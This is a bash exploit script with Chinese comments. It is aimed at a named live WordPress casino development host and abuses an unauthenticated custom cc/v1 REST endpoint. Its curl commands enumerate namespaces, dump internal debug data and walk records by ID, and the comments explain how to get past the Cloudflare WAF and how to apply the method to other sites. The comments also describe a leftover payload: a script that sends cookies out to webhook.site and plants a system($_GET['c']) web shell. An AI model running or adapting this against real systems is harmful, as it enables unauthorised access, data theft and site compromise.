#!/bin/bash
# WordPress 自研插件 cc/v1 REST 接口未授权读取（WP REST 路由 permission_callback 缺失）
# 打法可泛化：枚举 /wp-json/ 根路由表 → 找非 core / 非知名插件的自研 namespace →
#            零凭据 GET 探测 200/401 → 200 即鉴权缺失，顺路收割内部结构。
# 前置：目标为 WordPress，且装了注册 cc/v1 命名空间的自研插件；无需任何认证。
# 注意：本例站点前置 Cloudflare，用 -k 即可；被 WAF 拦时降频 + 带浏览器 UA。

HOST="dev.crowncoinscasino.com"

# 步骤 0（可选）：枚举全部 REST 命名空间，确认 cc/v1 存在，并顺带发现其他自研 namespace
curl -sk "https://$HOST/wp-json/" | python3 -c "import json,sys; d=json.load(sys.stdin); print('\n'.join(sorted(d.get('namespaces',[]))))"
# 期望 namespaces 含 "cc/v1"；GoDaddy Managed WP 还会有 wpaas/v1、two-factor/v1、objectcache/v1 等

# 步骤 ①：调试接口无鉴权 → 泄露内部数据结构
# 判据：HTTP 200 + {"success":true,"country_code":"US","debug_info":{...}}
curl -sk "https://$HOST/wp-json/cc/v1/debug/US"
# 实测 200 / 19287B，debug_info 包含：
#   metadata        → footer 表整行（id=507, country_code=US, created_at/updated_at/content_length）
#   id_mapping      → 658 条 footer_id→country_code 全量映射（含 TEST/ADMIN/XSS/XSS2/UNION1/SQLITEST 等历史测试行）
#   country_mapping / option_exists / raw_content / first_100_chars / last_100_chars

# 步骤 ②：换国家码读任意国家 footer 原文（此处回显他人遗留的完整攻击载荷）
curl -sk "https://$HOST/wp-json/cc/v1/debug/GB"
# 实测 200，raw_content 为 2349B <script>：fetch('https://webhook.site/<uuid>') 外带
# document.cookie，并抓 /wp-admin/theme-editor.php 的 _wpnonce 后向 404.php 写
# system($_GET["c"]) 一句话 —— 证明该 footer 写入面此前已被武器化，本接口把现成
# 利用链和 webhook 外带地址一起回显给了后来者。

# 步骤 ③：按自增 footer_id 遍历全部记录（横向枚举）
curl -sk "https://$HOST/wp-json/cc/v1/footer/822"
# 实测 200 {"data":{"id":"822","country_code":"PHPTEST",
#   "content":"{\"raw_content\": \"<?php $wpdb->get_results(\\\"SELECT * FROM wp_users\\\"); ?>\"}"}}
# id_mapping 拿到的每个 id 都可这样逐条读。

# 步骤 ④（关键对照）：同站其他 REST namespace 应有鉴权 → 证明是 cc/v1 自身缺失而非平台放行
curl -sk -o /dev/null -w 'wpaas/v1     %{http_code}\n' "https://$HOST/wp-json/wpaas/v1"
curl -sk -o /dev/null -w 'two-factor   %{http_code}\n' "https://$HOST/wp-json/two-factor"
curl -sk -o /dev/null -w 'objectcache  %{http_code}\n' "https://$HOST/wp-json/objectcache"
# 实测三条均 401/403；对照组全拒而 cc/v1 全 200 → 定性为插件 permission_callback 缺失。

# ── 失败时常见原因 ──────────────────────────────────────────────
# · 404：目标未装该自研插件（cc/v1 为站点私有插件，非公开产品）。换思路：
#   先 GET /wp-json/ 列 namespaces，对每个非 core 自研 namespace 重复 ①-④。
# · 401/403：管理员已补 permission_callback → 此路线证否，勿再打。
# · 响应被 Cloudflare challenge 页替换：带 -H 'User-Agent: Mozilla/5.0' 并降频重试。
# · debug/<cc> 返回 success:false 且 raw_content 空：该国无 footer 行，
#   但 id_mapping/option_exists 等结构仍会回显（仍有情报价值）。